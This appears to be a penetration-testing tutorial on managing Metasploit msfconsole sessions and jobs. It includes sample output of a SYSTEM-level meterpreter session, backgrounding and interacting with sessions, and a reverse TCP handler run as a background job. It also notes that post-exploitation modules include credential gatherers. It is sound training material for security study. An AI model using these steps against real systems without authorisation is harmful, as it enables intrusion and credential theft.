MSF console can manage multiple modules at once, this is one of the many reasons it provides the user with so much flexibility. This is done by creating **Sessions**, which creates dedicated control interfaces for all your deployed modules.

Once sessions have been created, were allowed to switch between them and link a different module to one of the back-grounded sessions to run on it or turn them into jobs. Note that once a session is placed in the background, it will continue to run, and our connection to the target host will persist. Sessions can also die if something goes wrong during the payload runtime, causing the communication channel to tear down.
### Using Sessions
While running any available exploits or auxiliary modules in msfconsole, we can background the session as long as they form a channel of comms with the target host. This can be done either by pressing the **[CTRL]+[Z]** combination or by typing the **background** command int he case of Meterpreter stages. This will prompt us with a confirmation message. After accepting the prompt, we will be taken back to the msfconsole prompt (**msf6 >**) and will immediately be able to launch a different module.
### Listing active session
TO list active sessions, we run the **sessions** command
```shell-session
msf6 exploit(windows/smb/psexec_psh) > sessions

Active sessions
===============

  Id  Name  Type                     Information                 Connection
  --  ----  ----                     -----------                 ----------
  1         meterpreter x86/windows  NT AUTHORITY\SYSTEM @ MS01  10.10.10.129:443 -> 10.10.10.205:50501 (10.10.10.205)
```
### Interacting with a Session
TO interact with a session, we use the **session -i [no.] **
```shell-session
msf6 exploit(windows/smb/psexec_psh) > sessions -i 1
[*] Starting interaction with 1...

meterpreter > 
```
This is specifically useful when running an additional module on an already exploited system with a formed, stable communication channel.

This can be done by back grounding our current session, which is formed due to the success of the first exploit, searching for the second module we wish to run, and, if made possible by the type of module selected, selecting the session number on which the module should be run.  This can be done from the second module's **show options** menu.
Usually, these modules can be found in the **post** category, referring to the Post-Exploitation modules. The main archetypes of modules in this category consist of credential gatherers, local exploit suggester, and internal network scanners.
## Jobs
For example, we are running an active exploit under a specific port and need this port for a different module, we cannot simply terminate the session using **[CTRL]+[C]** If we did, then we would need to use the **jobs** command to look at the currently active tasks running in the background and terminate the old ones to free up the port.
Other types of tasks inside sessions can also be converted into jobs to run in the background seamlessly, even if the session dies or disappears.

### Viewing the Jobs Command Help Menu
We can view the help menu for this command, like others, by typing **jobs -h**
```shell-session
msf6 exploit(multi/handler) > jobs -h
Usage: jobs [options]

Active job manipulation and interaction.

OPTIONS:

    -K        Terminate all running jobs.
    -P        Persist all running jobs on restart.
    -S <opt>  Row search filter.
    -h        Help banner.
    -i <opt>  Lists detailed information about a running job.
    -k <opt>  Terminate jobs by job ID and/or range.
    -l        List all running jobs.
    -p <opt>  Add persistence to job by job ID
    -v        Print more detailed info.  Use with -i and -l
```
### Viewing the Exploit Command Help Menu
When we run an exploit, we can run it as a job by typing **exploit -j**. Per the help menu for the **exploit** command, adding **-j** to our command. Instead of just **exploit** or **run**, will "run it in the context of a job."
```shell-session
msf6 exploit(multi/handler) > exploit -h
Usage: exploit [options]

Launches an exploitation attempt.

OPTIONS:

    -J        Force running in the foreground, even if passive.
    -e <opt>  The payload encoder to use.  If none is specified, ENCODER is used.
    -f        Force the exploit to run regardless of the value of MinimumRank.
    -h        Help banner.
    -j        Run in the context of a job.
	
<SNIP
```
## Running an Exploit as a Background Job
```shell-session
msf6 exploit(multi/handler) > exploit -j
[*] Exploit running as background job 0.
[*] Exploit completed, but no session was created.

[*] Started reverse TCP handler on 10.10.14.34:4444
```
### Listing Running jobs
To list all running jobs, simply pass the -l flag alongside the jobs command. To **kill [index no.]** command. Use the **jobs -K** command to kill all running jobs.
```shell-session
msf6 exploit(multi/handler) > jobs -l

Jobs
====

 Id  Name                    Payload                    Payload opts
 --  ----                    -------                    ------------
 0   Exploit: multi/handler  generic/shell_reverse_tcp  tcp://10.10.14.34:4444
```
